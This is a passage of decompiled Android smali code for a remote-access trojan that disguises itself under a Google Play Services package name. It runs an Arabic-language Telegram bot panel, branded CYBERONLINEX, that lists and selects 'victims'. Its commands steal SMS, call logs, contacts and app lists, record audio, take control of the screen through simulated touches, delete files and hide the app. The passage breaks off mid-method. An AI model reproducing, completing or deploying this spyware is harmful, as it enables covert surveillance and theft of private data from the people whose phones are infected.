.class public Lcom/google/android/gms/services/TelegramBot;
.super Ljava/lang/Object;
.source "TelegramBot.java"


# static fields
.field public static context:Landroid/content/Context;

.field private static forcedRestartMessageId:I

.field public static isRunning:Z

.field private static lastForcedRestartTime:J

.field public static lastId:J

.field public static lastRestartAttempt:J

.field public static lastSuccessfulConnection:J

.field public static statusMessageId:I

.field public static wasConnected:Z


# direct methods
.method static constructor <clinit>()V
    .locals 4

    .prologue
    const/4 v3, 0x1

    const/4 v2, 0x0

    const-wide/16 v0, 0x0

    .line 24
    sput-boolean v3, Lcom/google/android/gms/services/TelegramBot;->isRunning:Z

    .line 25
    sput v2, Lcom/google/android/gms/services/TelegramBot;->statusMessageId:I

    .line 26
    sput-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastId:J

    .line 27
    sput v2, Lcom/google/android/gms/services/TelegramBot;->forcedRestartMessageId:I

    .line 28
    sput-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastForcedRestartTime:J

    .line 29
    sput-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastRestartAttempt:J

    .line 30
    sput-boolean v3, Lcom/google/android/gms/services/TelegramBot;->wasConnected:Z

    .line 31
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    sput-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastSuccessfulConnection:J

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .prologue
    .line 13
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method static synthetic access$0()Ljava/lang/String;
    .locals 1

    .prologue
    .line 16
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getToken()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$1()Ljava/lang/String;
    .locals 1

    .prologue
    .line 20
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getChat()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$2(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 493
    invoke-static {p0}, Lcom/google/android/gms/services/TelegramBot;->answerCallbackQuery(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic access$3(Ljava/lang/String;)Ljava/lang/String;
    .locals 1

    .prologue
    .line 456
    invoke-static {p0}, Lcom/google/android/gms/services/TelegramBot;->downloadFile(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method static synthetic access$4(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 753
    invoke-static {p0}, Lcom/google/android/gms/services/TelegramBot;->handleCommand(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic access$5()J
    .locals 2

    .prologue
    .line 28
    sget-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastForcedRestartTime:J

    return-wide v0
.end method

.method static synthetic access$6(J)V
    .locals 0

    .prologue
    .line 28
    sput-wide p0, Lcom/google/android/gms/services/TelegramBot;->lastForcedRestartTime:J

    return-void
.end method

.method static synthetic access$7()V
    .locals 0

    .prologue
    .line 293
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->updateForcedRestartMessage()V

    return-void
.end method

.method private static answerCallbackQuery(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 495
    :try_start_0
    new-instance v0, Ljava/net/URL;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "https://api.telegram.org/bot"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getToken()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "/answerCallbackQuery?callback_query_id="

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 496
    const/16 v1, 0xbb8

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 497
    const/16 v1, 0xbb8

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 498
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I

    .line 499
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 501
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static deleteMessage(I)V
    .locals 2

    .prologue
    .line 446
    :try_start_0
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "https://api.telegram.org/bot"

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getToken()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "/deleteMessage?chat_id="

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getChat()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "&message_id="

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 447
    new-instance v1, Ljava/net/URL;

    invoke-direct {v1, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 448
    const-string v1, "GET"

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    .line 449
    const/16 v1, 0x1388

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 450
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->connect()V

    .line 451
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I

    .line 452
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 454
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method private static downloadFile(Ljava/lang/String;)Ljava/lang/String;
    .locals 8

    .prologue
    const/4 v1, 0x0

    .line 458
    :try_start_0
    new-instance v0, Ljava/net/URL;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "https://api.telegram.org/bot"

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getToken()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "/getFile?file_id="

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v0, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 459
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 460
    const/16 v2, 0x1388

    invoke-virtual {v0, v2}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 461
    const/16 v2, 0x1388

    invoke-virtual {v0, v2}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 462
    new-instance v2, Ljava/io/BufferedReader;

    new-instance v3, Ljava/io/InputStreamReader;

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 463
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 465
    :goto_0
    invoke-virtual {v2}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v3

    if-nez v3, :cond_0

    .line 466
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V

    .line 467
    new-instance v2, Lorg/json/JSONObject;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v2, v0}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 469
    const-string v0, "ok"

    invoke-virtual {v2, v0}, Lorg/json/JSONObject;->getBoolean(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_1

    .line 470
    const-string v0, "result"

    invoke-virtual {v2, v0}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    const-string v2, "file_path"

    invoke-virtual {v0, v2}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 471
    new-instance v0, Ljava/net/URL;

    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "https://api.telegram.org/file/bot"

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->getToken()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v4, "/"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v0, v3}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    .line 472
    const/16 v3, 0x1388

    invoke-virtual {v0, v3}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 473
    const/16 v3, 0x1388

    invoke-virtual {v0, v3}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 474
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v0

    .line 476
    const-string v3, "/"

    invoke-virtual {v2, v3}, Ljava/lang/String;->lastIndexOf(Ljava/lang/String;)I

    move-result v3

    add-int/lit8 v3, v3, 0x1

    invoke-virtual {v2, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v2

    .line 477
    const-string v3, "[^a-zA-Z0-9._-]"

    const-string v4, "_"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replaceAll(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 478
    new-instance v3, Ljava/io/File;

    sget-object v4, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    const/4 v5, 0x0

    invoke-virtual {v4, v5}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v4

    new-instance v5, Ljava/lang/StringBuilder;

    const-string v6, "\u062a\u062d\u0645\u064a\u0644_"

    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v6, "_"

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v3, v4, v2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 480
    new-instance v2, Ljava/io/FileOutputStream;

    invoke-direct {v2, v3}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 481
    const/16 v4, 0x2000

    new-array v4, v4, [B

    .line 483
    :goto_1
    invoke-virtual {v0, v4}, Ljava/io/InputStream;->read([B)I

    move-result v5

    if-gtz v5, :cond_2

    .line 484
    invoke-virtual {v2}, Ljava/io/FileOutputStream;->close()V

    .line 485
    invoke-virtual {v0}, Ljava/io/InputStream;->close()V

    .line 487
    invoke-virtual {v3}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    .line 490
    :goto_2
    return-object v0

    .line 465
    :cond_0
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto/16 :goto_0

    :catch_0
    move-exception v0

    :cond_1
    move-object v0, v1

    .line 490
    goto :goto_2

    .line 483
    :cond_2
    const/4 v6, 0x0

    invoke-virtual {v2, v4, v6, v5}, Ljava/io/FileOutputStream;->write([BII)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_1
.end method

.method private static getChat()Ljava/lang/String;
    .locals 1

    .prologue
    .line 21
    sget-object v0, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    return-object v0
.end method

.method private static getToken()Ljava/lang/String;
    .locals 1

    .prologue
    .line 17
    sget-object v0, Lcom/google/android/gms/services/GhostService;->TOKEN:Ljava/lang/String;

    return-object v0
.end method

.method private static handleCommand(Ljava/lang/String;)V
    .locals 8

    .prologue
    const/4 v7, 0x4

    const/4 v3, 0x3

    const/4 v6, 0x0

    const/4 v5, 0x2

    const/4 v4, 0x1

    .line 754
    const-string v0, " "

    invoke-virtual {p0, v0, v3}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v0

    .line 755
    aget-object v1, v0, v6

    invoke-virtual {v1}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v1

    .line 757
    const-string v2, "/start"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_0

    const-string v2, "/\u0627\u0644\u0642\u0627\u0626\u0645\u0629"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_1

    .line 758
    :cond_0
    const/4 v0, 0x5

    new-array v0, v0, [[Ljava/lang/String;

    .line 759
    new-array v1, v5, [Ljava/lang/String;

    const-string v2, "\ud83d\udcca \u0639\u062f\u062f \u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    aput-object v2, v1, v6

    const-string v2, "\ud83d\udcf1 \u0627\u062e\u062a\u064a\u0627\u0631 \u062c\u0647\u0627\u0632"

    aput-object v2, v1, v4

    aput-object v1, v0, v6

    .line 760
    new-array v1, v5, [Ljava/lang/String;

    const-string v2, "\ud83d\udc68\u200d\ud83d\udcbb \u0627\u0644\u0645\u0637\u0648\u0631 \u0648\u0627\u0644\u062a\u062d\u062f\u064a\u062b\u0627\u062a"

    aput-object v2, v1, v6

    const-string v2, "\ud83d\udee1\ufe0f \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632"

    aput-object v2, v1, v4

    aput-object v1, v0, v4

    .line 761
    new-array v1, v5, [Ljava/lang/String;

    const-string v2, "\ud83c\udfae \u0644\u0648\u062d\u0629 \u0627\u0644\u062a\u062d\u0643\u0645"

    aput-object v2, v1, v6

    const-string v2, "\ud83d\udccd \u0627\u0644\u0645\u0648\u0642\u0639"

    aput-object v2, v1, v4

    aput-object v1, v0, v5

    .line 762
    new-array v1, v5, [Ljava/lang/String;

    const-string v2, "\ud83d\udcf8 \u0633\u062d\u0628 \u0627\u0644\u0635\u0648\u0631"

    aput-object v2, v1, v6

    const-string v2, "\ud83c\udfa5 \u0633\u062d\u0628 \u0627\u0644\u0641\u064a\u062f\u064a\u0648\u0647\u0627\u062a"

    aput-object v2, v1, v4

    aput-object v1, v0, v3

    .line 763
    new-array v1, v5, [Ljava/lang/String;

    const-string v2, "\ud83c\udf99\ufe0f \u062a\u0633\u062c\u064a\u0644 \u0635\u0648\u062a"

    aput-object v2, v1, v6

    const-string v2, "\ud83d\udcc2 \u0627\u0644\u0645\u0644\u0641\u0627\u062a"

    aput-object v2, v1, v4

    aput-object v1, v0, v7

    .line 765
    const-string v1, "\ud83d\udd25 *CYBERONLINEX* \ud83d\udd25\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcf1 \u0645\u0631\u062d\u0628\u0627\u064b \u0628\u0643 \u0641\u064a \u0644\u0648\u062d\u0629 \u0627\u0644\u062a\u062d\u0643\u0645\n\ud83d\udc47 \u0627\u062e\u062a\u0631 \u0623\u062d\u062f \u0627\u0644\u0623\u0632\u0631\u0627\u0631:"

    invoke-static {v1, v0}, Lcom/google/android/gms/services/TelegramBot;->sendReplyKeyboard(Ljava/lang/String;[[Ljava/lang/String;)V

    .line 849
    :goto_0
    return-void

    .line 767
    :cond_1
    const-string v2, "/\u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_2

    .line 768
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->sendVictimsListToAdmin()V

    goto :goto_0

    .line 770
    :cond_2
    const-string v2, "/\u0627\u062e\u062a\u064a\u0627\u0631"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_3

    array-length v2, v0

    if-lt v2, v5, :cond_3

    .line 771
    aget-object v0, v0, v4

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->selectVictim(Ljava/lang/String;)V

    goto :goto_0

    .line 773
    :cond_3
    const-string v2, "/\u062a\u062d\u062f\u064a\u062b_\u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_4

    .line 774
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->refreshVictimsList()V

    goto :goto_0

    .line 776
    :cond_4
    const-string v2, "/\u062d\u0630\u0641_\u0645\u0644\u0641"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_5

    array-length v2, v0

    if-lt v2, v5, :cond_5

    .line 777
    aget-object v0, v0, v4

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->deleteSpecificFile(Ljava/lang/String;)V

    goto :goto_0

    .line 779
    :cond_5
    const-string v2, "/\u0636\u0628\u0637_\u0627\u0644\u0633\u0637\u0648\u0639"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_6

    array-length v2, v0

    if-lt v2, v5, :cond_6

    .line 780
    const/4 v1, 0x1

    :try_start_0
    aget-object v0, v0, v1

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->setBrightness(I)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 781
    :catch_0
    move-exception v0

    goto :goto_0

    .line 782
    :cond_6
    const-string v2, "/\u0646\u0642\u0631\u0629"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_7

    array-length v2, v0

    if-lt v2, v3, :cond_7

    .line 784
    const/4 v1, 0x1

    :try_start_1
    aget-object v1, v0, v1

    invoke-static {v1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v1

    const/4 v2, 0x2

    aget-object v0, v0, v2

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    invoke-static {v1, v0}, Lcom/google/android/gms/services/DeviceControls;->simulateTouch(II)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    .line 786
    :catch_1
    move-exception v0

    goto :goto_0

    .line 787
    :cond_7
    const-string v2, "/\u0633\u062d\u0628"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_8

    array-length v2, v0

    const/4 v3, 0x5

    if-lt v2, v3, :cond_8

    .line 789
    const/4 v1, 0x1

    :try_start_2
    aget-object v1, v0, v1

    invoke-static {v1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v1

    const/4 v2, 0x2

    aget-object v2, v0, v2

    invoke-static {v2}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v2

    const/4 v3, 0x3

    aget-object v3, v0, v3

    invoke-static {v3}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v3

    const/4 v4, 0x4

    aget-object v0, v0, v4

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    invoke-static {v1, v2, v3, v0}, Lcom/google/android/gms/services/DeviceControls;->simulateSwipe(IIII)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_2

    goto/16 :goto_0

    .line 791
    :catch_2
    move-exception v0

    goto/16 :goto_0

    .line 792
    :cond_8
    const-string v2, "/\u0633\u062d\u0628_\u0631\u0633\u0627\u0626\u0644"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_9

    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllSMS()V

    goto/16 :goto_0

    .line 793
    :cond_9
    const-string v2, "/\u0633\u062d\u0628_\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_a

    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllCallLogs()V

    goto/16 :goto_0

    .line 794
    :cond_a
    const-string v2, "/\u0633\u062d\u0628_\u062c\u0647\u0627\u062a"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_b

    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllContacts()V

    goto/16 :goto_0

    .line 795
    :cond_b
    const-string v2, "/\u0641\u0644\u0627\u0634_\u062a\u0634\u063a\u064a\u0644"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_c

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->flashOn()V

    goto/16 :goto_0

    .line 796
    :cond_c
    const-string v2, "/\u0641\u0644\u0627\u0634_\u0625\u064a\u0642\u0627\u0641"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_d

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->flashOff()V

    goto/16 :goto_0

    .line 797
    :cond_d
    const-string v2, "/\u062a\u0633\u062c\u064a\u0644_\u0628\u062f\u0621"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_e

    invoke-static {}, Lcom/google/android/gms/services/Features;->startAudioRecording()V

    goto/16 :goto_0

    .line 798
    :cond_e
    const-string v2, "/\u062a\u0633\u062c\u064a\u0644_\u0625\u064a\u0642\u0627\u0641"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_f

    invoke-static {}, Lcom/google/android/gms/services/Features;->stopAudioRecording()V

    goto/16 :goto_0

    .line 799
    :cond_f
    const-string v2, "/\u0627\u0647\u062a\u0632\u0627\u0632_\u0628\u062f\u0621"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_10

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startVibrate()V

    goto/16 :goto_0

    .line 800
    :cond_10
    const-string v2, "/\u0627\u0647\u062a\u0632\u0627\u0632_\u0625\u064a\u0642\u0627\u0641"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_11

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopVibrate()V

    goto/16 :goto_0

    .line 801
    :cond_11
    const-string v2, "/\u0625\u062e\u0641\u0627\u0621"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_12

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->hideApp()V

    goto/16 :goto_0

    .line 802
    :cond_12
    const-string v2, "/\u0625\u0638\u0647\u0627\u0631"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_13

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->showApp()V

    goto/16 :goto_0

    .line 803
    :cond_13
    const-string v2, "/\u0645\u0639\u0644\u0648\u0645\u0627\u062a"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_14

    invoke-static {}, Lcom/google/android/gms/services/Features;->sendInfoMenu()V

    goto/16 :goto_0

    .line 804
    :cond_14
    const-string v2, "/\u062e\u0644\u0641\u064a\u0629"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_15

    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->setWallpaperFromDevice()V

    goto/16 :goto_0

    .line 805
    :cond_15
    const-string v2, "/\u0642\u0627\u0626\u0645\u0629_\u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_16

    .line 806
    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllInstalledApps()Ljava/lang/String;

    move-result-object v0

    .line 807
    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 809
    :cond_16
    const-string v2, "/\u062a\u0634\u063a\u064a\u0644_\u0635\u0648\u062a"

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_17

    array-length v2, v0

    if-lt v2, v5, :cond_17

    .line 810
    aget-object v0, v0, v4

    invoke-static {v0}, Lcom/google/android/gms/services/DeviceControls;->playMp3FromUrl(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 812
    :cond_17
    const-string v0, "/\u062a\u0633\u062c\u064a\u0644_\u0635\u0648\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_18

    .line 813
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startRecordingAudio()V

    goto/16 :goto_0

    .line 815
    :cond_18
    const-string v0, "/\u0625\u064a\u0642\u0627\u0641_\u0635\u0648\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_19

    .line 816
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopRecordingAudio()V

    goto/16 :goto_0

    .line 818
    :cond_19
    const-string v0, "/\u0625\u062e\u0641\u0627\u0621_\u062f\u064a\u0646\u0627\u0645\u064a\u0643\u064a"

